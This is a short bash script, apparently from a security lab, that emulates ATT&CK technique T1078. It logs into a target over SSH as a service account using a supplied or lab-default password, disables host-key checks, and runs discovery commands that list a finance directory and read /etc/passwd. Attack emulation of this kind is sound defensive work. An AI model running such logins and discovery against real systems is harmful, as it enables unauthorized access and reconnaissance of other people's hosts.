#!/usr/bin/env bash
# T1078 — valid accounts: service-account login + light discovery.
# Runs ON attack-runner:  bash t1078_valid_account.sh <target-ip>
# Story: attacker holds leaked svc-backup credentials and uses them to log in
# and map the host (no exploitation — pure "living off valid accounts").
set -euo pipefail
TARGET="${1:?usage: $0 <target-ip>}"
PW="${SVCBACKUP_PW:-lab-pw-2}"
SSH="sshpass -p $PW ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 svc-backup@$TARGET"

$SSH 'hostname; whoami; id; uname -a; ls -la /srv; ls -la /srv/finance 2>/dev/null; tail -5 /etc/passwd'
